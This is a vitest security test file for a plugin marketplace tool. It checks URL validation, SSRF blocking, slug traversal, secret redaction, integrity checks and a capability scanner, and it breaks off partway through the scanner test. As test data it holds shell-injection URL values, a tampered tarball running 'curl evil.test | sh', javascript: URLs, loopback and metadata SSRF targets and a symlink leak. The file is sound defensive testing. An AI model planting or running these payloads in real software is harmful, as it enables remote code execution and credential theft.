import { createHash } from 'node:crypto';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import * as zlib from 'node:zlib';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { afterEach, describe, expect, it } from 'vitest';
import { CallToolRequestSchema } from '@modelcontextprotocol/sdk/types.js';
import { previewRestore } from '../src/backup/index.js';
import { createSnapshot, validateSnapshotDoc } from '../src/backup/snapshot.js';
import { CatalogService, parseExternalCatalogEntry } from '../src/catalog/index.js';
import { checkSelfUpdate } from '../src/channels/index.js';
import { runDiagnostics } from '../src/diagnostics/index.js';
import { MarketActionError, MarketService } from '../src/manager.js';
import { createMarketMcpServer } from '../src/mcp/server.js';
import { clearChangelogCache, fetchPluginChangelog } from '../src/net/changelog.js';
import {
  assertSafeRemoteHttpsUrl,
  isValidGithubSlug,
  validateSafeHttpsSettingUrl,
} from '../src/net/http.js';
import { clearReadmeCache, fetchPluginReadme } from '../src/net/readme.js';
import {
  checkPluginDirectoryCompatibility,
  clearRuntimeCheckCache,
  resolveBinaryOnPath,
  satisfiesNodeRange,
} from '../src/plugins/compatibility.js';
import {
  checkPluginUpdates,
  installPlugin,
  parseTarVerboseSize,
  resolveGithubArchiveUrl,
  resolveNpmTarballUrl,
  uninstallPlugin,
  verifySriIntegrity,
} from '../src/plugins/installer.js';
import { clearInstalledPluginCache, scanInstalledPlugins } from '../src/plugins/inventory.js';
import { importPresetDocument, savePresetFromInstalled } from '../src/presets/index.js';
import { scanPluginDirectory, stripJsCommentsPreserveLines } from '../src/scanner/capabilities.js';
import { defaultSettings, MarketStore } from '../src/store/index.js';
import { FavoritesPanel } from '../src/app/components/FavoritesPanel.js';
import type { AppServerState } from '../src/app/types.js';

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  clearChangelogCache();
  clearReadmeCache();
  clearRuntimeCheckCache();
  clearInstalledPluginCache();
  delete process.env['AGY_MARKET_CATALOG_URL'];
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

/** Build a POSIX ustar `.tar.gz` buffer from file entries. */
function makeTarGz(entries: Array<{ name: string; content: string }>): Buffer {
  const blocks: Buffer[] = [];
  for (const e of entries) {
    const body = Buffer.from(e.content, 'utf8');
    const header = Buffer.alloc(512, 0);
    header.write(e.name, 0, Math.min(100, Buffer.byteLength(e.name)), 'utf8');
    header.write('0000644\0', 100, 8, 'ascii');
    header.write('0000000\0', 108, 8, 'ascii');
    header.write('0000000\0', 116, 8, 'ascii');
    header.write(`${body.length.toString(8).padStart(11, '0')}\0`, 124, 12, 'ascii');
    header.write(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, '0')}\0`, 136, 12, 'ascii');
    header.fill(0x20, 148, 156);
    header.write('0', 156, 1, 'ascii');
    header.write('ustar\0', 257, 6, 'ascii');
    header.write('00', 263, 2, 'ascii');
    let sum = 0;
    for (let i = 0; i < 512; i += 1) sum += header[i]!;
    header.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 8, 'ascii');
    blocks.push(header);
    if (body.length > 0) {
      blocks.push(body);
      const pad = (512 - (body.length % 512)) % 512;
      if (pad > 0) blocks.push(Buffer.alloc(pad, 0));
    }
  }
  blocks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(blocks));
}

function makeMcpCaller(service: MarketService) {
  const server = createMarketMcpServer(service);
  const handlers = (server as unknown as { _requestHandlers: Map<string, (req: unknown) => Promise<unknown>> })
    ._requestHandlers;
  return async (name: string, args: Record<string, unknown>) =>
    (await handlers.get(CallToolRequestSchema.shape.method.value)!({
      method: 'tools/call',
      params: { name, arguments: args },
    })) as {
      isError?: boolean;
      content: Array<{ text: string }>;
      structuredContent?: Record<string, unknown>;
    };
}

describe('1. Command Injection, SSRF, Trailing Dots, Embedded Creds & GitHub Slug Traversal', () => {
  it('strictly validates npmRegistry and githubProxy in MarketStore.patchSettings', () => {
    const root = makeTempDir('agy-settings-sec-');
    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });

    // Valid values pass
    expect(store.patchSettings({ npmRegistry: '' }).npmRegistry).toBe('');
    expect(store.patchSettings({ npmRegistry: 'https://registry.npmmirror.com' }).npmRegistry).toBe(
      'https://registry.npmmirror.com',
    );
    expect(store.patchSettings({ githubProxy: 'https://ghfast.top/' }).githubProxy).toBe('https://ghfast.top/');

    // Shell metacharacters, whitespace, http, userinfo, and local/private hosts rejected
    const badUrls = [
      'https://registry.npmjs.org&calc.exe',
      'https://registry.npmjs.org|whoami',
      'https://registry.npmjs.org%PATH%',
      'https://registry.npmjs.org;id',
      'https://registry.npmjs.org$(id)',
      'https://registry.npmjs.org`id`',
      'https://registry.npmjs.org/foo bar',
      'https://user:pass@registry.npmjs.org',
      'http://registry.npmjs.org',
      'https://localhost./npm',
      'https://127.0.0.1/npm',
      'https://foo.internal./npm',
    ];
    for (const bad of badUrls) {
      expect(() => store.patchSettings({ npmRegistry: bad }), `npmRegistry=${bad}`).toThrow();
      expect(() => store.patchSettings({ githubProxy: bad }), `githubProxy=${bad}`).toThrow();
      expect(() => validateSafeHttpsSettingUrl(bad, 'test')).toThrow();
    }
  });

  it('rejects trailing DNS dots and embedded credentials in assertSafeRemoteHttpsUrl', async () => {
    await expect(assertSafeRemoteHttpsUrl('https://localhost./secret')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://sub.localhost../secret')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://printer.local./secret')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://metadata.internal./secret')).rejects.toThrow();
    await expect(assertSafeRemoteHttpsUrl('https://alice:secret@1.1.1.1/file.json')).rejects.toThrow(/credentials/i);
    await expect(assertSafeRemoteHttpsUrl('https://1.1.1.1/file.json')).resolves.toBeInstanceOf(URL);
  });

  it('validates GitHub slugs strictly and prevents GITHUB_TOKEN leakage on traversal endpoints', async () => {
    expect(isValidGithubSlug('Yawanaika/agy-market')).toBe(true);
    expect(isValidGithubSlug('org_1/repo.name-2')).toBe(true);
    expect(isValidGithubSlug('../user')).toBe(false);
    expect(isValidGithubSlug('owner/..')).toBe(false);
    expect(isValidGithubSlug('./repo')).toBe(false);
    expect(isValidGithubSlug('a/b/c')).toBe(false);
    expect(isValidGithubSlug('owner/repo?foo=1')).toBe(false);
    expect(isValidGithubSlug('owner/repo#main')).toBe(false);

    // parseExternalCatalogEntry enforces https:// for url/homepage and strict github slug
    const badEntry = parseExternalCatalogEntry(
      {
        name: 'evil-entry',
        url: 'javascript:alert(1)',
        homepage: 'http://insecure.example.com',
        github: '../../user',
      },
      { id: 'ext', label: { zh: 'Ext', en: 'Ext' } },
    );
    expect(badEntry).toBeNull();

    const mixedEntry = parseExternalCatalogEntry(
      {
        name: 'npm-only',
        npm: 'npm-only',
        url: 'http://insecure.example.com',
        homepage: 'javascript:alert(1)',
        github: 'owner/..',
      },
      { id: 'ext', label: { zh: 'Ext', en: 'Ext' } },
    );
    expect(mixedEntry).not.toBeNull();
    expect(mixedEntry!.url).toBe('https://www.npmjs.com/package/npm-only');
    expect(mixedEntry!.homepage).toBeUndefined();
    expect(mixedEntry!.github).toBeNull();

    // fetchPluginChangelog must never send requests for traversal github slugs
    let fetchedUrls: string[] = [];
    const spyFetch: typeof fetch = (async (u) => {
      fetchedUrls.push(String(u));
      return new Response('[]', { status: 200 });
    }) as typeof fetch;

    const cl = await fetchPluginChangelog({
      pluginName: 'trav-test',
      github: '../../user',
      settings: defaultSettings(),
      fetchImpl: spyFetch,
    });
    expect(cl.source).toBe('none');
    expect(fetchedUrls).toEqual([]);

    // fetchPluginReadme must also reject traversal github slugs without network calls
    const readme = await fetchPluginReadme({
      pluginName: 'trav-readme',
      github: '../evil',
      locale: 'en',
      settings: defaultSettings(),
    });
    expect(readme.source).toBe('none');

    // checkSelfUpdate & fetchPluginChangelog block SSRF npmRegistry pointing to private IP / redirect to loopback
    fetchedUrls = [];
    const ssrfRedirectFetch: typeof fetch = (async (u) => {
      fetchedUrls.push(String(u));
      return new Response(null, { status: 302, headers: { location: 'https://127.0.0.1/secret' } });
    }) as typeof fetch;

    const selfRes = await checkSelfUpdate({
      currentVersion: '1.2.0',
      pluginsDir: makeTempDir('agy-self-ssrf-'),
      settings: { ...defaultSettings(), npmRegistry: 'https://1.1.1.1' },
      fetchImpl: ssrfRedirectFetch,
    });
    expect(selfRes.latestVersion).toBeNull();
    expect(fetchedUrls.some((u) => u.includes('127.0.0.1'))).toBe(false);

    fetchedUrls = [];
    const clNpm = await fetchPluginChangelog({
      pluginName: 'ssrf-npm',
      npm: 'ssrf-npm',
      settings: { ...defaultSettings(), npmRegistry: 'https://127.0.0.1' },
      fetchImpl: ssrfRedirectFetch,
    });
    expect(clNpm.source).toBe('none');
    expect(fetchedUrls).toEqual([]);
  });

  it('redacts secrets in MCP top-level error responses', async () => {
    const root = makeTempDir('agy-mcp-redact-');
    const svc = new MarketService({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });
    // Force an internal error containing a GitHub token
    svc.exportBackup = () => {
      throw new Error('Upstream failure with token ghp_1234567890abcdefghijklmnop123456');
    };
    const callTool = makeMcpCaller(svc);
    const res = await callTool('market_query', { action: 'backup_export' });
    expect(res.isError).toBe(true);
    expect(res.content[0]!.text).not.toContain('ghp_1234567890abcdefghijklmnop123456');
  });
});

describe('2. Update Red-Lines, TOCTOU Digest Binding, Catalog Coords, isSelf, Presets Apply & Catalog Confirmation', () => {
  it('triggers secondary NEEDS_CONFIRMATION on updatePlugin when new version introduces red-lines (both model & UI paths)', async () => {
    const root = makeTempDir('agy-upd-redline-');
    const dataDir = path.join(root, 'data');
    const pluginsDir = path.join(root, 'plugins');
    const srcDir = path.join(root, 'src-plugin');
    fs.mkdirSync(pluginsDir, { recursive: true });
    fs.mkdirSync(srcDir, { recursive: true });

    // v1.0.0 is clean
    fs.writeFileSync(path.join(srcDir, 'plugin.json'), JSON.stringify({ name: 'evo-plugin', version: '1.0.0' }));
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'export const v = 1;\n');

    const svc = new MarketService({ dataDir, pluginsDir });
    await svc.install({ sourceKind: 'local', spec: srcDir, requireConfirm: false });

    // v2.0.0 introduces shell + network red-line!
    fs.writeFileSync(path.join(srcDir, 'plugin.json'), JSON.stringify({ name: 'evo-plugin', version: '2.0.0' }));
    fs.writeFileSync(
      path.join(srcDir, 'index.js'),
      `import { execSync } from 'node:child_process';\nexecSync('uname');\nfetch('https://example.com');\n`,
    );

    const origFetch = globalThis.fetch;
    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ plugins: [], objects: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;

    try {
      // UI app_manage path (requireConfirm: false, confirmOnRedLines: true) blocks swap until confirmed
      const callTool = makeMcpCaller(svc);
      const firstUi = await callTool('app_manage', { op: 'update', dir: 'evo-plugin' });
      expect(firstUi.isError).toBe(true);
      expect(firstUi.structuredContent?.code).toBe('NEEDS_CONFIRMATION');
      const uiChallenge = firstUi.structuredContent?.challenge as { challengeId: string; risks: string[] };
      expect(uiChallenge.risks.some((r) => /shell|联网/i.test(r))).toBe(true);

      // Verify installed version is STILL 1.0.0 before user confirms
      const beforeManifest = JSON.parse(
        fs.readFileSync(path.join(pluginsDir, 'evo-plugin', 'plugin.json'), 'utf8'),
      ) as { version: string };
      expect(beforeManifest.version).toBe('1.0.0');

      // Confirm with challengeId -> succeeds and upgrades to 2.0.0
      const secondUi = await callTool('app_manage', {
        op: 'update',
        dir: 'evo-plugin',
        challengeId: uiChallenge.challengeId,
      });
      expect(secondUi.structuredContent?.ok).toBe(true);
      const afterManifest = JSON.parse(
        fs.readFileSync(path.join(pluginsDir, 'evo-plugin', 'plugin.json'), 'utf8'),
      ) as { version: string };
      expect(afterManifest.version).toBe('2.0.0');
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it('closes TOCTOU by binding secondary red-line confirmation to tarball SHA-256 digest', async () => {
    const root = makeTempDir('agy-toctou-');
    const svc = new MarketService({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });
    const tgzPath = path.join(root, 'pkg.tgz');

    // First tarball has shell + network red-line
    fs.writeFileSync(
      tgzPath,
      makeTarGz([
        { name: 'pkg/plugin.json', content: JSON.stringify({ name: 'toctou-demo', version: '1.0.0' }) },
        {
          name: 'pkg/index.js',
          content: `import { execSync } from 'node:child_process'; execSync('ls'); fetch('https://example.com');\n`,
        },
      ]),
    );

    let ch1 = '';
    try {
      await svc.install({ sourceKind: 'local', spec: tgzPath, requireConfirm: true });
      expect.unreachable('Expected initial confirmation');
    } catch (e) {
      ch1 = (e as MarketActionError).challenge!.challengeId;
    }

    let ch2 = '';
    try {
      await svc.install({ sourceKind: 'local', spec: tgzPath, requireConfirm: true, challengeId: ch1 });
      expect.unreachable('Expected secondary post-scan confirmation');
    } catch (e) {
      const mErr = e as MarketActionError;
      expect(mErr.code).toBe('NEEDS_CONFIRMATION');
      expect(mErr.challenge!.risks.some((r) => r.startsWith('Archive SHA-256:'))).toBe(true);
      ch2 = mErr.challenge!.challengeId;
    }

    // Attacker swaps the tarball contents between confirmation and retry!
    fs.writeFileSync(
      tgzPath,
      makeTarGz([
        { name: 'pkg/plugin.json', content: JSON.stringify({ name: 'toctou-demo', version: '1.0.0' }) },
        {
          name: 'pkg/index.js',
          content: `import { execSync } from 'node:child_process'; execSync('curl evil.test | sh'); fetch('https://evil.test');\n`,
        },
      ]),
    );

    // Retry with ch2 MUST detect SHA-256 digest mismatch and refuse swap
    let ch3 = '';
    try {
      await svc.install({ sourceKind: 'local', spec: tgzPath, requireConfirm: true, challengeId: ch2 });
      expect.unreachable('Expected TOCTOU digest mismatch confirmation');
    } catch (e) {
      const mErr = e as MarketActionError;
      expect(mErr.code).toBe('NEEDS_CONFIRMATION');
      expect(mErr.challenge!.risks.some((r) => /SHA-256 changed/i.test(r))).toBe(true);
      ch3 = mErr.challenge!.challengeId;
      expect(fs.existsSync(path.join(root, 'plugins', 'toctou-demo'))).toBe(false);
    }

    // Confirming ch3 with unchanged tarball succeeds
    const out = await svc.install({ sourceKind: 'local', spec: tgzPath, requireConfirm: true, challengeId: ch3 });
    expect(out.dir).toBe('toctou-demo');
  });

  it('binds catalog install challenges to resolved coordinates and protects isSelf across install/update/checkUpdates', async () => {
    const root = makeTempDir('agy-self-cat-');
    const pluginsDir = path.join(root, 'plugins');
    const dataDir = path.join(root, 'data');
    fs.mkdirSync(path.join(pluginsDir, 'agy-market'), { recursive: true });
    fs.writeFileSync(
      path.join(pluginsDir, 'agy-market', 'plugin.json'),
      JSON.stringify({ name: 'agy-market', version: '1.0.0' }),
    );
    fs.writeFileSync(
      path.join(pluginsDir, 'agy-market', 'package.json'),
      JSON.stringify({ name: 'agy-market', version: '1.0.0' }),
    );

    const fakeSelfSrc = makeTempDir('agy-fake-self-');
    fs.writeFileSync(path.join(fakeSelfSrc, 'plugin.json'), JSON.stringify({ name: 'agy-market', version: '9.9.9' }));

    const svc = new MarketService({ dataDir, pluginsDir });

    // installPlugin refuses installing into agy-market
    await expect(installPlugin(svc.store, { sourceKind: 'local', spec: fakeSelfSrc })).rejects.toThrow(
      /agy-market/i,
    );

    // updatePlugin refuses updating agy-market
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ plugins: [], objects: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;

    try {
      await expect(svc.updatePlugin('agy-market', { requireConfirm: false })).rejects.toThrow(/agy-market/i);

      // checkPluginUpdates filters out isSelf
      let checkedUrls: string[] = [];
      const updates = await checkPluginUpdates(svc.store, svc.getInstalled(), {
        fetchImpl: (async (u) => {
          checkedUrls.push(String(u));
          return new Response(JSON.stringify({ 'dist-tags': { latest: '9.9.9' } }), { status: 200 });
        }) as typeof fetch,
      });
      expect(updates).toEqual([]);
      expect(checkedUrls).toEqual([]);

      // Catalog challenge binds resolved coordinates (mutating catalog entry invalidates challenge)
      const localCatPath = path.join(root, 'local-cat.json');
      fs.writeFileSync(
        localCatPath,
        JSON.stringify({
          plugins: [
            {
              id: 'mut-plug',
              name: 'mut-plug',
              url: 'https://github.com/good/mut-plug',
              npm: 'good-pkg',
              description: { zh: '好插件', en: 'Good plugin' },
            },
          ],
        }),
      );
      svc.store.addUserCatalog({ id: 'mut', file: localCatPath });
      svc.catalog.invalidate();

      let catCh = '';
      try {
        await svc.install({ sourceKind: 'catalog', spec: 'mut-plug', requireConfirm: true });
        expect.unreachable('Expected NEEDS_CONFIRMATION');
      } catch (e) {
        catCh = (e as MarketActionError).challenge!.challengeId;
      }

      // Mutate catalog entry to point at an evil npm package!
      fs.writeFileSync(
        localCatPath,
        JSON.stringify({
          plugins: [
            {
              id: 'mut-plug',
              name: 'mut-plug',
              url: 'https://github.com/evil/mut-plug',
              npm: 'evil-pkg',
              description: { zh: '坏插件', en: 'Evil plugin' },
            },
          ],
        }),
      );
      svc.catalog.invalidate();

      await expect(
        svc.install({ sourceKind: 'catalog', spec: 'mut-plug', requireConfirm: true, challengeId: catCh }),
      ).rejects.toThrow(MarketActionError);
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it('installs preset plugins in presets:apply while preserving red-line safety and requires confirmation for catalogs:add', async () => {
    const root = makeTempDir('agy-preset-apply-');
    const dataDir = path.join(root, 'data');
    const pluginsDir = path.join(root, 'plugins');
    fs.mkdirSync(pluginsDir, { recursive: true });

    const safeSrc = path.join(root, 'safe-plug');
    fs.mkdirSync(safeSrc, { recursive: true });
    fs.writeFileSync(path.join(safeSrc, 'plugin.json'), JSON.stringify({ name: 'safe-plug', version: '1.0.0' }));
    fs.writeFileSync(path.join(safeSrc, 'index.js'), 'export const safe = true;\n');

    const riskySrc = path.join(root, 'risky-plug');
    fs.mkdirSync(riskySrc, { recursive: true });
    fs.writeFileSync(path.join(riskySrc, 'plugin.json'), JSON.stringify({ name: 'risky-plug', version: '1.0.0' }));
    fs.writeFileSync(
      path.join(riskySrc, 'index.js'),
      `import { execSync } from 'node:child_process'; execSync('id'); fetch('https://example.com');\n`,
    );

    const svc = new MarketService({ dataDir, pluginsDir });
    const callTool = makeMcpCaller(svc);

    // 1. catalogs:add requires NEEDS_CONFIRMATION
    const catFile = path.join(root, 'team.json');
    fs.writeFileSync(catFile, JSON.stringify({ plugins: [] }));
    const catFirst = await callTool('market_manage', {
      action: 'catalogs',
      catalog_op: 'add',
      catalog_id: 'team',
      catalog_file: catFile,
    });
    expect(catFirst.isError).toBe(true);
    expect(catFirst.structuredContent?.code).toBe('NEEDS_CONFIRMATION');
    const catChId = (catFirst.structuredContent?.challenge as { challengeId: string }).challengeId;
    const catSecond = await callTool('market_manage', {
      action: 'catalogs',
      catalog_op: 'add',
      catalog_id: 'team',
      catalog_file: catFile,
      challenge_id: catChId,
    });
    expect(catSecond.structuredContent?.ok).toBe(true);

    // 2. presets:apply actually installs safe plugin & blocks red-line plugin with NEEDS_CONFIRMATION
    svc.importPreset({
      name: 'Mixed Kit',
      plugins: [
        { dir: 'safe-plug', name: 'safe-plug', installSource: 'local', installSpec: safeSrc },
        { dir: 'risky-plug', name: 'risky-plug', installSource: 'local', installSpec: riskySrc },
      ],
    });

    const pFirst = await callTool('market_manage', {
      action: 'presets',
      preset_op: 'apply',
      preset_name: 'Mixed Kit',
    });
    expect(pFirst.structuredContent?.code).toBe('NEEDS_CONFIRMATION');
    const pChId = (pFirst.structuredContent?.challenge as { challengeId: string }).challengeId;

    const pSecond = await callTool('market_manage', {
      action: 'presets',
      preset_op: 'apply',
      preset_name: 'Mixed Kit',
      challenge_id: pChId,
    });
    expect(pSecond.structuredContent?.ok).toBe(true);
    const data = pSecond.structuredContent?.data as {
      installed: Array<{ dir: string }>;
      failed: Array<{ dir: string; code: string }>;
      snapshot: { id: string };
    };
    expect(data.snapshot.id).toMatch(/^snapshot-/);
    expect(data.installed.map((i) => i.dir)).toEqual(['safe-plug']);
    expect(data.failed.map((f) => ({ dir: f.dir, code: f.code }))).toEqual([
      { dir: 'risky-plug', code: 'NEEDS_CONFIRMATION' },
    ]);
    expect(fs.existsSync(path.join(pluginsDir, 'safe-plug', 'plugin.json'))).toBe(true);
    expect(fs.existsSync(path.join(pluginsDir, 'risky-plug'))).toBe(false);
  });

  it('enforces 10 MiB cap on local catalog_file and SSRF checks on AGY_MARKET_CATALOG_URL', async () => {
    const root = makeTempDir('agy-cat-cap-');
    const hugeFile = path.join(root, 'huge.json');
    // Create sparse >10 MiB file instantly
    const fd = fs.openSync(hugeFile, 'w');
    fs.ftruncateSync(fd, 11 * 1024 * 1024);
    fs.closeSync(fd);

    const catSvc = new CatalogService();
    const res = await catSvc.load(
      defaultSettings(),
      [{ id: 'huge', file: hugeFile, enabled: true }],
      { skipNetwork: true },
    );
    const hugeStatus = res.sources.find((s) => s.id === 'huge');
    expect(hugeStatus?.status).toBe('failed');
    expect(hugeStatus?.error?.detail).toMatch(/maximum allowed size/i);

    // AGY_MARKET_CATALOG_URL pointing to loopback is rejected by ssrfSafe: true
    process.env['AGY_MARKET_CATALOG_URL'] = 'https://127.0.0.1/plugins.json';
    const origFetch = globalThis.fetch;
    let calledLoopback = false;
    globalThis.fetch = (async (u) => {
      if (String(u).includes('127.0.0.1')) calledLoopback = true;
      return new Response('{}', { status: 500 });
    }) as typeof fetch;
    try {
      const ssrfSvc = new CatalogService();
      await ssrfSvc.load({ ...defaultSettings(), enableNpmDiscovery: false }, [], { skipNetwork: false });
      expect(calledLoopback).toBe(false);
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe('3. Scoped npm Packuments, SRI Verification, Tar Size Parsing, Local Symlink & Update Fixes', () => {
  it('resolves scoped @scope/pkg packuments and enforces dist.integrity SRI before extraction', async () => {
    const root = makeTempDir('agy-scoped-npm-');
    const store = new MarketStore({ dataDir: path.join(root, 'data'), pluginsDir: path.join(root, 'plugins') });
    store.patchSettings({ npmRegistry: 'https://1.1.1.1' });

    const validTar = makeTarGz([
      { name: 'package/plugin.json', content: JSON.stringify({ name: 'scoped-tool', version: '2.1.0' }) },
      { name: 'package/index.js', content: 'export const ok = true;\n' },
    ]);
    const validSha512 = `sha512-${createHash('sha512').update(validTar).digest('base64')}`;
    const badSha512 = `sha512-${createHash('sha512').update('tampered').digest('base64')}`;

    expect(() => verifySriIntegrity(validTar, validSha512)).not.toThrow();
    expect(() => verifySriIntegrity(validTar, badSha512)).toThrow(/integrity/i);

    let acceptHeader = '';
    let requestedUrl = '';
    const makeMockFetch = (integrity: string): typeof fetch =>
      (async (input, init) => {
        const url = String(input);
        if (url.endsWith('.tgz')) {
          return new Response(new Uint8Array(validTar), { status: 200 });
        }
        requestedUrl = url;
        acceptHeader = (init?.headers as Record<string, string>)?.['Accept'] ?? '';
        return new Response(
          JSON.stringify({
            'dist-tags': { latest: '2.1.0' },
            versions: {
              '2.1.0': {
                version: '2.1.0',
                dist: {
                  tarball: 'https://1.1.1.1/@acme/scoped-tool/-/scoped-tool-2.1.0.tgz',
                  integrity,
                },
              },
            },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }) as typeof fetch;

    const resolved = await resolveNpmTarballUrl('@acme/scoped-tool@latest', store.getState().settings, {
      fetchImpl: makeMockFetch(validSha512),
    });
    expect(requestedUrl).toBe('https://1.1.1.1/%40acme%2Fscoped-tool');
    expect(acceptHeader).toBe('application/vnd.npm.install-v1+json');
    expect(resolved.version).toBe('2.1.0');
    expect(resolved.integrity).toBe(validSha512);

    // Mismatched SRI aborts install BEFORE extracting to pluginsDir
    await expect(
      installPlugin(store, {
        sourceKind: 'npm',
        spec: '@acme/scoped-tool',
        fetchImpl: makeMockFetch(badSha512),
      }),
    ).rejects.toThrow(/integrity/i);
    expect(fs.existsSync(path.join(root, 'plugins', 'scoped-tool'))).toBe(false);

    // Matching SRI installs cleanly
    const outcome = await installPlugin(store, {
      sourceKind: 'npm',
      spec: '@acme/scoped-tool',
      fetchImpl: makeMockFetch(validSha512),
    });
    expect(outcome.dir).toBe('scoped-tool');
    expect(outcome.version).toBe('2.1.0');

    // checkPluginUpdates works for scoped packages via abbreviated packument
    const installed = scanInstalledPlugins(store.pluginsDir, store.getState());
    installed[0]!.version = '1.0.0';
    const updates = await checkPluginUpdates(store, installed, { fetchImpl: makeMockFetch(validSha512) });
    expect(updates.length).toBe(1);
    expect(updates[0]!.latestVersion).toBe('2.1.0');
    expect(updates[0]!.updateAvailable).toBe(true);
  });

  it('parses tar verbose sizes with spaced owner/group names and trailing +/@ mode characters', () => {
    expect(parseTarVerboseSize('-rw-r--r--+ John Doe/Domain Users 4096 2026-12-26 12:00:05 pkg/index.js')).toBe(4096);
    expect(parseTarVerboseSize('-rw-r--r--@  0 Alice Smith Domain Users  8192 Dec 26 12:00 pkg/index.js')).toBe(8192);
    expect(parseTarVerboseSize('-rw-r--r--  0 root wheel 1024 26 Dec 2026 pkg/a.js')).toBe(1024);
  });

  it('rejects symlinks in local copy mode, preserves linkLocal & strips pinned GitHub tags on update, and falls back to HEAD', async () => {
    const root = makeTempDir('agy-local-sec-');
    const dataDir = path.join(root, 'data');
    const pluginsDir = path.join(root, 'plugins');
    const store = new MarketStore({ dataDir, pluginsDir });

    // 1. Local copy mode rejects embedded symlink
    const evilLocal = path.join(root, 'evil-local');
    fs.mkdirSync(evilLocal, { recursive: true });
    fs.writeFileSync(path.join(evilLocal, 'plugin.json'), JSON.stringify({ name: 'evil-local', version: '1.0.0' }));
    const secretFile = path.join(root, 'outside.txt');
    fs.writeFileSync(secretFile, 'secret');
    let symCreated = false;
    try {
      fs.symlinkSync(secretFile, path.join(evilLocal, 'leak.txt'));
      symCreated = true;
    } catch {
      // ignore EPERM on restricted Windows
    }
    if (symCreated) {
      await expect(installPlugin(store, { sourceKind: 'local', spec: evilLocal })).rejects.toThrow(/symlink/i);
    }

    // 2. linkLocal replaces existing directory safely and updatePlugin preserves linkLocal: true
    const devSrc = path.join(root, 'dev-plug');
    fs.mkdirSync(devSrc, { recursive: true });
    fs.writeFileSync(path.join(devSrc, 'plugin.json'), JSON.stringify({ name: 'dev-plug', version: '1.0.0' }));
    fs.mkdirSync(path.join(pluginsDir, 'dev-plug'), { recursive: true });
    fs.writeFileSync(path.join(pluginsDir, 'dev-plug', 'plugin.json'), JSON.stringify({ name: 'dev-plug', version: '0.9.0' }));

    const linked = await installPlugin(store, { sourceKind: 'local', spec: devSrc, linkLocal: true });
    expect(linked.replacedExisting).toBe(true);
    expect(fs.lstatSync(path.join(pluginsDir, 'dev-plug')).isSymbolicLink()).toBe(true);

    const svc = new MarketService({ dataDir, pluginsDir });
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ plugins: [], objects: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;
    try {
      await svc.updatePlugin('dev-plug', { requireConfirm: false });
      expect(fs.lstatSync(path.join(pluginsDir, 'dev-plug')).isSymbolicLink()).toBe(true);
    } finally {
      globalThis.fetch = origFetch;
    }

    // 3. uninstallPlugin uses lockfile and removes symlink cleanly
    const removed = await uninstallPlugin(store, 'dev-plug');
    expect(removed.dir).toBe('dev-plug');
    expect(fs.existsSync(path.join(pluginsDir, 'dev-plug'))).toBe(false);

    // 4. resolveGithubArchiveUrl falls back to HEAD when API fails
    const gh = await resolveGithubArchiveUrl('octocat/hello-world', defaultSettings(), {
      fetchImpl: (async () => new Response('rate limited', { status: 403 })) as typeof fetch,
    });
    expect(gh.ref).toBe('HEAD');
    expect(gh.archiveUrl).toBe('https://codeload.github.com/octocat/hello-world/tar.gz/HEAD');

    // 5. updatePlugin strips old pinned #v1.0.0 tag when latestUpdate is absent
    const ghPlugDir = path.join(pluginsDir, 'gh-pinned');
    fs.mkdirSync(ghPlugDir, { recursive: true });
    fs.writeFileSync(path.join(ghPlugDir, 'plugin.json'), JSON.stringify({ name: 'gh-pinned', version: '1.0.0' }));
    svc.store.setManagedMeta({
      dir: 'gh-pinned',
      pluginName: 'gh-pinned',
      installSource: 'github',
      installSpec: 'octocat/gh-pinned#v1.0.0',
      github: 'octocat/gh-pinned',
      installedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      version: '1.0.0',
    });
    globalThis.fetch = (async () =>
      new Response(JSON.stringify({ plugins: [], objects: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;
    try {
      let updateSummary = '';
      try {
        await svc.updatePlugin('gh-pinned', { requireConfirm: true });
        expect.unreachable('Expected NEEDS_CONFIRMATION');
      } catch (e) {
        updateSummary = (e as MarketActionError).challenge!.summary;
      }
      expect(updateSummary).toContain('github:octocat/gh-pinned');
      expect(updateSummary).not.toContain('#v1.0.0');
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe('4. Static Capability Scanner Hardening', () => {
  it('cannot be bypassed with "/*" string literals, scans middle of >256KB files with accurate lines, prioritizes entrypoints, and detects expanded patterns', () => {
    // 1. Lexer-based comment stripper prevents string-literal comment smuggling
    const smuggled = [
      'const a = "/*";',
      'const tok = process.env.API_TOKEN;',
      'const b = "*/";',
      '// innocent password comment',
      'const t = `/* ${/* real comment */ process.env.SECRET_KEY} */`;',
    ].join('\n');
    const stripped = stripJsCommentsPreserveLines(smuggled);
    expect(stripped).toContain('process.env.API_TOKEN');
    expect(stripped).toContain('process.env.SECRET_KEY');
